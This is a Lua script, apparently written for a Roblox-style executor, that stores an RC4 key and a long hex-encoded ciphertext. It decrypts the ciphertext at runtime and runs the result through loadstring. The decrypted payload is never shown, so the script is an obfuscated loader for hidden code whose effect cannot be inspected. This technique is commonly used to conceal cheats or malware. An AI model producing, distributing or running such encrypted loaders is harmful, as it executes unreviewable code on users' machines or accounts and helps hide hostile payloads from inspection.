--[[ ⚓ El Capitan on top ]]
local k="832171a052dfc050501ad22cf14474eaa7de2a34bbd2e49806e3cee49a32e2a1"
local d="2700ea4939dd732a0b59be648cda6cac2a6daa8f2bb68a848c93dc8da44db266e96fcb17284a2e5d339b6c48474edcb98a3593ea5e10b9064bb36a0ebfae5cdc4e436b530e87b3fc40e1dcef19e4221dceafe56cdefd7b0138c898a74983082aa77231f66cf14dc13fb878577b70b65e87f268e176d17f0e1c3251b009f894500a87ffaad185f576d60af0e532e8591ffbad9813b5b1e42d5727a7883a8db60efeae5742d28efa3d3e364a9da9b0686fd7ce2e83f5208dde4411bb32a06021194efc186127c190cab9ee739a42563f8677d046e10c135cf0b577643c2b92917564d96130020d64d4e67d941fbc709a620478120eaf9f0a4cd70f12fc1ebedab89ec21f287650d8ca0a2bac9d8a04c113f2af4b1230d28c8de7ba3e3a0165d7e4c361db64e26390ea114efecbec599df31998439ef75599c27593e689a2da1f335ab6682ef66ec6e3aca1845caa16c8990cbe8ad83a3d8b0fd379888b9a9c3d333ac38a10b686ccc6f1a4d105dfd8d4d360d3ee1b31b1f61adc033f337d65f8458933821df6710d3ba5214f91286a13bb94257baebfbca55511d227c2f58961ba7aac1726efc769067c452add666a328ea27eac54f46140ec2aed50f71e42a329e693acf1761b399cbe0c86154073723a05346f174912b75f9dc9e971c64703042f23642343f8fe21daa8645d30505f5e02862311bc447908eb0a17fe7985b436966421d9da2abc727a78d98cbb104eb3c03c1ead41b9260f9ea10ac226537ed154dd8a500fc216b0444016c7e7dd591114d51f4e626c511d7ae81936249fd0de9a1588c111889d8973d6941e4493ac77ff67d2e8452c07574d84b948e5e2d9d099e2e2da1a301b2327bb7cf447c6515c8dd3ef9202888bc069c6874a73151c61854f500e51f8a3b899e77805c2cfba9af2ad9af908ab74f501e0594bcbb1"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
